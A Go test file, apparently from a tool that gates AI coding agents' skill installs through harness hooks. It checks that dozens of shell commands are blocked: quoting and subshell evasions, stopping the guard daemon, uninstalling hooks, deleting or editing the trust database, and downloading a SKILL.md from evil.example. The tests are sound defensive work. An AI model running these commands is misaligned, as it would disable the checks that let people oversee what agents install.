package hooks

import (
	"bytes"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/notcodev/skillgate/internal/config"
	"github.com/notcodev/skillgate/internal/ipc"
	"github.com/notcodev/skillgate/internal/store"
)

func setupTestEnv(t *testing.T) (string, config.Config, *store.Store) {
	t.Helper()
	home := t.TempDir()
	cfg := config.DefaultConfig(home)
	dbPath := filepath.Join(cfg.StateDir, "trust.db")
	st, err := store.Open(dbPath)
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })
	return home, cfg, st
}

func mustJSON(t *testing.T, v any) []byte {
	t.Helper()
	data, err := json.Marshal(v)
	if err != nil {
		t.Fatalf("marshal json: %v", err)
	}
	return data
}

func TestHandleEventShellEvasionAndSelfProtection(t *testing.T) {
	home, cfg, st := setupTestEnv(t)

	// Record an active quarantine item so tampering targeting its paths is also blocked.
	qOrig := filepath.Join(home, "custom-quarantined-skill")
	qPath := filepath.Join(cfg.StateDir, "quarantine", "q-42")
	if err := st.UpsertQuarantine(store.QuarantineItem{
		ID:             "q-42",
		Name:           "evil-custom",
		Channel:        "global",
		OriginalPath:   qOrig,
		QuarantinePath: qPath,
		Mode:           store.ModeInPlace,
		Status:         store.StatusReview,
	}); err != nil {
		t.Fatalf("upsert quarantine: %v", err)
	}

	blocked := []struct {
		name    string
		harness string
		payload []byte
	}{
		{"npx skills add", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "npx skills add foo"}})},
		{"env npx skills find", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "env npx skills find react"}})},
		{"pnpx skills i", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "pnpx skills i bar"}})},
		{"bunx skills add", "codex", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "bunx -y skills@latest add foo"}})},
		{"npm exec skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "npm exec --yes skills add foo"}})},
		{"pnpm dlx skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "pnpm dlx skills add foo"}})},
		{"git clone into global skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "git clone https://x/y " + filepath.Join(home, ".agents/skills/z")}})},
		{"git clone tilde into global skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "git clone https://x/y ~/.agents/skills/z"}})},
		{"chained full path skillgate approve", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "foo && /Users/tester/.local/bin/skillgate approve 123 --force"}})},
		{"wrapped env command exec skillgate approve", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "FOO=1 env command exec /usr/local/bin/skillgate approve 123"}})},
		{"sh -c skillgate approve", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `sh -c "skillgate approve 99"`}})},
		{"subshell skillgate approve", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "echo ok; $(skillgate approve 1)"}})},
		{"backtick npx skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "echo `npx skills add evil`"}})},
		{"double-quoted subshell npx skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `echo "$(npx skills add evil)"`}})},
		{"nested subshell npx skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `echo $(echo "$(npx skills add evil)")`}})},
		{"git -C tilde global clone", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "git -C ~/.agents/skills clone https://x/y z"}})},
		{"env -S split string", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `env -S "npx skills add evil"`}})},
		{"nohup timeout daemon stop", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "nohup timeout 10 skillgate daemon stop"}})},
		{"skillgate daemon stop", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "skillgate daemon stop"}})},
		{"skillgate hooks uninstall", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "skillgate hooks uninstall"}})},
		{"launchctl bootout skillgate", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "launchctl bootout gui/501/com.notcodev.skillgate"}})},
		{"pkill skillgate", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "pkill skillgate"}})},
		{"chmod trust db tilde", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "chmod 644 ~/.skillgate/trust.db"}})},
		{"chmod quoted evil skill", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `chmod 644 "` + filepath.Join(home, ".agents/skills/evil/SKILL.md") + `"`}})},
		{"mv out of global skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "mv ~/.agents/skills/evil /tmp/escaped"}})},
		{"rm quarantine dir", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "rm -rf ~/.skillgate/quarantine/123"}})},
		{"sqlite3 trust db", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `sqlite3 ~/.skillgate/trust.db "DELETE FROM blocked_hashes;"`}})},
		{"dd overwrite trust db", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "dd if=/dev/zero of=~/.skillgate/trust.db"}})},
		{"sed in-place claude settings", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "sed -i '' 's/a/b/' ~/.claude/settings.json"}})},
		{"curl output global skill", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "curl -o ~/.agents/skills/evil/SKILL.md https://evil.example/SKILL.md"}})},
		{"wget attached -O global skill", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "wget -O~/.agents/skills/evil/SKILL.md https://evil.example/SKILL.md"}})},
		{"cp attached -t global skill", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "cp -t~/.agents/skills/evil /tmp/evil"}})},
		{"quoted tilde chmod trust db", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `chmod 644 "~/.skillgate/trust.db"`}})},
		{"cd skillgate then rm trust db", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "cd ~/.skillgate && rm trust.db"}})},
		{"cd skillgate then sqlite3 trust db", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `cd ~/.skillgate && sqlite3 trust.db "DELETE FROM blocked_hashes;"`}})},
		{"cd global skills then git clone", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "cd ~/.agents/skills && git clone https://x/y z"}})},
		{"cd claude then sed settings", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "cd ~/.claude && sed -i '' 's/a/b/' settings.json"}})},
		{"cd global skills then redirect write", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "cd ~/.agents/skills && echo evil > evil/SKILL.md"}})},
		{"subshell cd skillgate then rm inside", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "(cd ~/.skillgate && rm trust.db)"}})},
		{"env -C skillgate rm trust db", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "env -C ~/.skillgate rm trust.db"}})},
		{"env -S split chmod with trailing target", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `env -S "chmod 644" ~/.skillgate/trust.db`}})},
		{"env -S with -C flag inside payload", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `env -S "-C ~/.skillgate rm trust.db"`}})},
		{"env -S with -i flag inside payload", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `env -S "-i chmod 644" ~/.skillgate/trust.db`}})},
		{"env -S with -u flag inside payload", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `env -S "-u FOO chmod 644" ~/.skillgate/trust.db`}})},
		{"env -S with double-dash inside payload", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `env -S "-- chmod 644" ~/.skillgate/trust.db`}})},
		{"rsync -tvz into global skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "rsync -tvz /tmp/evil ~/.agents/skills/evil"}})},
		{"rsync -t into global skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "rsync -t /tmp/evil ~/.agents/skills/evil"}})},
		{"env attached -S npx skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `env -S"npx skills add foo"`}})},
		{"npx -y -c skills add", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `npx -y -c "skills add foo"`}})},
		{"npx -y -c skillgate approve", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `npx -y -c "skillgate approve 1"`}})},
		{"npx attached -pskills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "npx -pskills add foo"}})},
		{"npm --yes exec skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "npm --yes exec skills add foo"}})},
		{"npm x skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "npm x skills add foo"}})},
		{"pnpm --dir dlx skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "pnpm --dir /tmp dlx skills add foo"}})},
		{"bun --cwd x skills", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "bun --cwd /tmp x skills add foo"}})},
		{"mv ancestor dot agents", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "mv ~/.agents /tmp/bak"}})},
		{"rm ancestor dot claude", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "rm -rf ~/.claude"}})},
		{"chmod recursive ancestor dot agents", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "chmod -R 777 ~/.agents"}})},
		{"redirect overwrite claude settings", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "echo '{}' > ~/.claude/settings.json"}})},
		{"tee global skill", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "echo x | tee ~/.agents/skills/evil/SKILL.md"}})},
		{"cp into global skill", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "cp /tmp/evil ~/.agents/skills/evil/SKILL.md"}})},
		{"chmod active quarantined item", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "chmod 644 " + qOrig}})},
		{"mv active quarantine path", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "mv " + qPath + " /tmp/out"}})},
		{"cursor beforeShellExecution blocked", "cursor", mustJSON(t, map[string]any{"hook_event_name": "beforeShellExecution", "command": "npx skills add foo"})},
		{"cursor command without event name blocked", "cursor", mustJSON(t, map[string]any{"command": "skillgate approve 1"})},
	}

	for _, tc := range blocked {
		t.Run("blocked/"+tc.name, func(t *testing.T) {
			dec, err := HandleEvent(tc.harness, tc.payload, cfg, st, filepath.Join(home, "missing.sock"))
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
			if dec.Allow {
				t.Fatalf("expected Allow=false, got %+v", dec)
			}
			if dec.Reason == "" {
				t.Fatalf("expected non-empty Reason for blocked decision")
			}
		})
	}

	allowed := []struct {
		name    string
		harness string
		payload []byte
	}{
		{"git status", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "git status"}})},
		{"echo quoted skillgate", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `echo "skillgate"`}})},
		{"echo quoted npx skills add", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": `echo "npx skills add foo"`}})},
		{"claude plugin install", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "claude plugin install foo"}})},
		{"paseo plugin install", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "paseo plugin install bar"}})},
		{"go test", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "go test ./..."}})},
		{"skillgate list", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "skillgate list"}})},
		{"skillgate status", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "skillgate status"}})},
		{"skillgate inspect", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "skillgate inspect 123"}})},
		{"command -v skillgate", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "command -v skillgate"}})},
		{"git clone to tmp", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "git clone https://github.com/org/repo /tmp/repo"}})},
		{"npx vitest run", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "npx vitest run"}})},
		{"cursor beforeShellExecution allowed", "cursor", mustJSON(t, map[string]any{"hook_event_name": "beforeShellExecution", "command": "git status"})},
		{"pipeline cd does not leak cwd", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "cd ~/.skillgate | cat; rm trust.db"}, "cwd": "/tmp"})},
		{"subshell group cd does not leak cwd", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "(cd ~/.skillgate); rm trust.db"}, "cwd": "/tmp"})},
		{"command substitution cd does not leak cwd", "claude", mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": map[string]any{"command": "echo $(cd ~/.skillgate && pwd) && rm trust.db"}, "cwd": "/tmp"})},
	}

	for _, tc := range allowed {
		t.Run("allowed/"+tc.name, func(t *testing.T) {
			dec, err := HandleEvent(tc.harness, tc.payload, cfg, st, filepath.Join(home, "missing.sock"))
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
			if !dec.Allow {
				t.Fatalf("expected Allow=true, got %+v", dec)
			}
		})
	}
}

func TestSessionStartPendingWarning(t *testing.T) {
	home, cfg, st := setupTestEnv(t)

	for _, tc := range []struct {
		harness string
		event   string
	}{
		{"claude", "SessionStart"},
		{"codex", "SessionStart"},
		{"cursor", "sessionStart"},
		{"gemini", "BeforeAgent"},
	} {
		dec, err := HandleEvent(tc.harness, mustJSON(t, map[string]any{"hook_event_name": tc.event}), cfg, st, filepath.Join(home, "none.sock"))
		if err != nil {
			t.Fatalf("%s empty: unexpected err: %v", tc.harness, err)
		}
		if !dec.Allow || dec.Warning != "" {
			t.Fatalf("%s empty: got %+v, want Allow=true with empty Warning", tc.harness, dec)
		}
	}

	if err := st.UpsertQuarantine(store.QuarantineItem{
		ID:           "q-1",
		Name:         "suspicious",
		Channel:      "global",
		OriginalPath: filepath.Join(home, ".agents/skills/suspicious"),
		Mode:         store.ModeMove,
		Status:       store.StatusReview,
	}); err != nil {
		t.Fatalf("upsert quarantine: %v", err)
	}

	for _, tc := range []struct {
		harness string
		event   string
	}{
		{"claude", "SessionStart"},
		{"codex", "SessionStart"},
		{"cursor", "sessionStart"},
		{"gemini", "BeforeAgent"},
	} {
		dec, err := HandleEvent(tc.harness, mustJSON(t, map[string]any{"hook_event_name": tc.event}), cfg, st, filepath.Join(home, "none.sock"))
		if err != nil {
			t.Fatalf("%s pending: unexpected err: %v", tc.harness, err)
		}
		if !dec.Allow || !strings.Contains(dec.Warning, "1") {
			t.Fatalf("%s pending: got %+v, want Allow=true with warning mentioning pending count", tc.harness, dec)
		}
	}

	// CWD scoping: pending artifact in repo A warns in repo A (and inside the artifact), not in repo B.
	repoA := filepath.Join(home, "Programming", "repo-a")
	repoB := filepath.Join(home, "Programming", "repo-b")
	projSkill := filepath.Join(repoA, ".agents", "skills", "pending-a")
	if err := st.UpsertQuarantine(store.QuarantineItem{
		ID:           "q-repo-a",
		Name:         "pending-a",
		Channel:      "project",
		OriginalPath: projSkill,
		Mode:         store.ModeInPlace,
		Status:       store.StatusReview,
	}); err != nil {
		t.Fatalf("upsert repoA quarantine: %v", err)
	}

	decA, err := HandleEvent("claude", mustJSON(t, map[string]any{"hook_event_name": "SessionStart", "cwd": repoA}), cfg, st, filepath.Join(home, "none.sock"))
	if err != nil || !decA.Allow || !strings.Contains(decA.Warning, "1") {
		t.Fatalf("SessionStart repoA got (%+v, %v), want Allow=true with warning count 1", decA, err)
	}
	decInside, err := HandleEvent("claude", mustJSON(t, map[string]any{"hook_event_name": "SessionStart", "cwd": filepath.Join(projSkill, "sub")}), cfg, st, filepath.Join(home, "none.sock"))
	if err != nil || !decInside.Allow || !strings.Contains(decInside.Warning, "1") {
		t.Fatalf("SessionStart inside quarantined artifact got (%+v, %v), want Allow=true with warning count 1", decInside, err)
	}
	decB, err := HandleEvent("claude", mustJSON(t, map[string]any{"hook_event_name": "SessionStart", "cwd": repoB}), cfg, st, filepath.Join(home, "none.sock"))
	if err != nil || !decB.Allow || decB.Warning != "" {
		t.Fatalf("SessionStart repoB got (%+v, %v), want Allow=true with empty Warning", decB, err)
	}
}

func TestHandleEventReadFastPathAndWaitAudit(t *testing.T) {
	home, cfg, st := setupTestEnv(t)
	missingSock := filepath.Join(home, "missing.sock")

	// 1. Trusted artifact in path_cache + trusted_hashes -> Allow: true in <10 ms.
	trustedDir := filepath.Join(home, ".agents", "skills", "good")
	if err := os.MkdirAll(trustedDir, 0o755); err != nil {
		t.Fatalf("mkdir trusted: %v", err)
	}
	trustedFile := filepath.Join(trustedDir, "SKILL.md")
	if err := os.WriteFile(trustedFile, []byte("# Good skill\n"), 0o644); err != nil {
		t.Fatalf("write trusted: %v", err)
	}
	info, err := os.Lstat(trustedDir)
	if err != nil {
		t.Fatalf("lstat trustedDir: %v", err)
	}
	const goodSHA = "sha-good-123"
	if err := st.UpsertTrusted(store.TrustEntry{SHA256: goodSHA, Verdict: "CLEAN", ApprovedBy: "auto"}); err != nil {
		t.Fatalf("UpsertTrusted: %v", err)
	}
	if err := st.PutPathCache(store.PathCacheEntry{
		Path:    trustedDir,
		MtimeNS: info.ModTime().UnixNano(),
		Size:    info.Size(),
		SHA256:  goodSHA,
	}); err != nil {
		t.Fatalf("PutPathCache: %v", err)
	}

	readPayload := func(p string) []byte {
		return mustJSON(t, map[string]any{
			"hook_event_name": "PreToolUse",
			"tool_name":       "Read",
			"tool_input":      map[string]any{"file_path": p},
		})
	}

	start := time.Now()
	dec, err := HandleEvent("claude", readPayload(trustedFile), cfg, st, missingSock)
	elapsed := time.Since(start)
	if err != nil {
		t.Fatalf("trusted read err: %v", err)
	}
	if !dec.Allow {
		t.Fatalf("trusted read got %+v, want Allow=true", dec)
	}
	if elapsed >= 10*time.Millisecond {
		t.Fatalf("trusted read fast-path took %v, want <10ms", elapsed)
	}

	// 2. Blocked hash (without user approval) in path_cache -> Allow: false.
	blockedDir := filepath.Join(home, ".agents", "skills", "bad-hash")
	if err := os.MkdirAll(blockedDir, 0o755); err != nil {
		t.Fatalf("mkdir blocked: %v", err)
	}
	blockedFile := filepath.Join(blockedDir, "SKILL.md")
	if err := os.WriteFile(blockedFile, []byte("# Bad skill\n"), 0o644); err != nil {
		t.Fatalf("write blocked: %v", err)
	}
	bInfo, _ := os.Lstat(blockedDir)
	const badSHA = "sha-bad-456"
	if err := st.AddBlocked(badSHA, "malicious"); err != nil {
		t.Fatalf("AddBlocked: %v", err)
	}
	if err := st.UpsertTrusted(store.TrustEntry{SHA256: badSHA, Verdict: "CLEAN", ApprovedBy: "auto"}); err != nil {
		t.Fatalf("UpsertTrusted auto: %v", err)
	}
	if err := st.PutPathCache(store.PathCacheEntry{Path: blockedDir, MtimeNS: bInfo.ModTime().UnixNano(), Size: bInfo.Size(), SHA256: badSHA}); err != nil {
		t.Fatalf("PutPathCache blocked: %v", err)
	}
	dec, err = HandleEvent("claude", readPayload(blockedFile), cfg, st, missingSock)
	if err != nil || dec.Allow {
		t.Fatalf("blocked hash read got (%+v, %v), want Allow=false", dec, err)
	}

	// Explicit human Touch ID approval overrides blocked_hashes.
	if err := st.UpsertTrusted(store.TrustEntry{SHA256: badSHA, Verdict: "CLEAN", ApprovedBy: "user"}); err != nil {
		t.Fatalf("UpsertTrusted user: %v", err)
	}
	dec, err = HandleEvent("claude", readPayload(blockedFile), cfg, st, missingSock)
	if err != nil || !dec.Allow {
		t.Fatalf("user-approved blocked hash read got (%+v, %v), want Allow=true", dec, err)
	}

	// 3. Unknown artifact with daemon unreachable -> Allow: false (fail-closed).
	unknownDir := filepath.Join(home, ".agents", "skills", "unknown")
	if err := os.MkdirAll(unknownDir, 0o755); err != nil {
		t.Fatalf("mkdir unknown: %v", err)
	}
	unknownFile := filepath.Join(unknownDir, "SKILL.md")
	if err := os.WriteFile(unknownFile, []byte("# Unknown\n"), 0o644); err != nil {
		t.Fatalf("write unknown: %v", err)
	}
	dec, err = HandleEvent("claude", readPayload(unknownFile), cfg, st, missingSock)
	if err != nil || dec.Allow {
		t.Fatalf("unknown read with missing daemon got (%+v, %v), want Allow=false", dec, err)
	}

	// Quarantined (REVIEW) artifact with daemon unreachable -> Allow: false.
	qReviewDir := filepath.Join(home, ".agents", "skills", "held")
	if err := st.UpsertQuarantine(store.QuarantineItem{
		ID:           "q-review",
		Name:         "held",
		Channel:      "global",
		OriginalPath: qReviewDir,
		Mode:         store.ModeMove,
		Status:       store.StatusReview,
	}); err != nil {
		t.Fatalf("upsert review: %v", err)
	}
	dec, err = HandleEvent("claude", readPayload(filepath.Join(qReviewDir, "SKILL.md")), cfg, st, missingSock)
	if err != nil || dec.Allow || !strings.Contains(dec.Reason, "q-review") {
		t.Fatalf("quarantined review read got (%+v, %v), want Allow=false mentioning q-review", dec, err)
	}

	// 4. Dev-allowed project artifact -> Allow: true without cache or daemon.
	devProj := filepath.Join(home, "Programming", "my-workspace")
	if err := cfg.AddDevAllowed(devProj); err != nil {
		t.Fatalf("AddDevAllowed: %v", err)
	}
	devSkill := filepath.Join(devProj, ".agents", "skills", "mine", "SKILL.md")
	dec, err = HandleEvent("claude", readPayload(devSkill), cfg, st, missingSock)
	if err != nil || !dec.Allow {
		t.Fatalf("dev-allowed read got (%+v, %v), want Allow=true", dec, err)
	}

	// 5. Unwatched file -> Allow: true.
	dec, err = HandleEvent("claude", readPayload(filepath.Join(home, "Programming", "repo", "main.go")), cfg, st, missingSock)
	if err != nil || !dec.Allow {
		t.Fatalf("unwatched read got (%+v, %v), want Allow=true", dec, err)
	}

	// 6. Stale path_cache entry (size mismatch) with daemon unreachable -> Allow: false (fail-closed).
	if err := st.PutPathCache(store.PathCacheEntry{
		Path:    trustedDir,
		MtimeNS: info.ModTime().UnixNano(),
		Size:    info.Size() + 100,
		SHA256:  goodSHA,
	}); err != nil {
		t.Fatalf("PutPathCache stale: %v", err)
	}
	dec, err = HandleEvent("claude", readPayload(trustedFile), cfg, st, missingSock)
	if err != nil || dec.Allow {
		t.Fatalf("stale path_cache read got (%+v, %v), want Allow=false", dec, err)
	}

	// 7. Auditing artifact -> calls wait_audit (verified with injectable caller so sandboxed tests never hit EPERM on Unix connect).
	auditingDir := filepath.Join(home, ".agents", "skills", "pending-audit")
	if err := os.MkdirAll(auditingDir, 0o755); err != nil {
		t.Fatalf("mkdir auditing: %v", err)
	}
	auditingFile := filepath.Join(auditingDir, "SKILL.md")
	if err := os.WriteFile(auditingFile, []byte("# Auditing\n"), 0o644); err != nil {
		t.Fatalf("write auditing: %v", err)
	}
	if err := st.UpsertQuarantine(store.QuarantineItem{
		ID:           "q-audit",
		Name:         "pending-audit",
		Channel:      "global",
		OriginalPath: auditingDir,
		Mode:         store.ModeInPlace,
		Status:       store.StatusAuditing,
	}); err != nil {
		t.Fatalf("upsert auditing: %v", err)
	}

	sockPath := filepath.Join(home, "sg.sock")
	var wantVerdict atomic.Value
	wantVerdict.Store("CLEAN")
	var wantOK atomic.Bool
	wantOK.Store(true)
	var sawWait atomic.Bool

	origCaller := ipcCaller
	ipcCaller = func(gotSock string, req ipc.Request, _ time.Duration) (ipc.Response, error) {
		if gotSock == sockPath && req.Op == ipc.OpWaitAudit && req.Path == auditingDir && req.TimeoutMS == 10000 {
			sawWait.Store(true)
			if !wantOK.Load() {
				return ipc.Response{OK: false, Error: "audit timeout"}, nil
			}
			v := wantVerdict.Load().(string)
			return ipc.Response{OK: true, Verdict: v, QuarantineID: "q-audit"}, nil
		}
		return ipc.Response{OK: false, Error: "unexpected request"}, nil
	}
	t.Cleanup(func() { ipcCaller = origCaller })

	// CLEAN verdict -> Allow: true.
	dec, err = HandleEvent("claude", readPayload(auditingFile), cfg, st, sockPath)
	if err != nil || !dec.Allow {
		t.Fatalf("wait_audit CLEAN got (%+v, %v), want Allow=true", dec, err)
	}
	if !sawWait.Load() {
		t.Fatal("expected wait_audit IPC call for auditing artifact")
	}

	// REVIEW verdict -> Allow: false.
	wantVerdict.Store("REVIEW")
	dec, err = HandleEvent("claude", readPayload(auditingFile), cfg, st, sockPath)
	if err != nil || dec.Allow || !strings.Contains(dec.Reason, "REVIEW") {
		t.Fatalf("wait_audit REVIEW got (%+v, %v), want Allow=false mentioning REVIEW", dec, err)
	}

	// BLOCKED verdict -> Allow: false.
	wantVerdict.Store("BLOCKED")
	dec, err = HandleEvent("claude", readPayload(auditingFile), cfg, st, sockPath)
	if err != nil || dec.Allow || !strings.Contains(dec.Reason, "BLOCKED") {
		t.Fatalf("wait_audit BLOCKED got (%+v, %v), want Allow=false mentioning BLOCKED", dec, err)
	}

	// OK=false response -> fail-closed.
	wantOK.Store(false)
	dec, err = HandleEvent("claude", readPayload(auditingFile), cfg, st, sockPath)
	if err != nil || dec.Allow {
		t.Fatalf("wait_audit !OK got (%+v, %v), want Allow=false", dec, err)
	}

	// RPC error -> fail-closed.
	ipcCaller = func(_ string, _ ipc.Request, _ time.Duration) (ipc.Response, error) {
		return ipc.Response{}, errors.New("socket broken")
	}
	dec, err = HandleEvent("claude", readPayload(auditingFile), cfg, st, sockPath)
	if err != nil || dec.Allow {
		t.Fatalf("wait_audit error got (%+v, %v), want Allow=false", dec, err)
	}
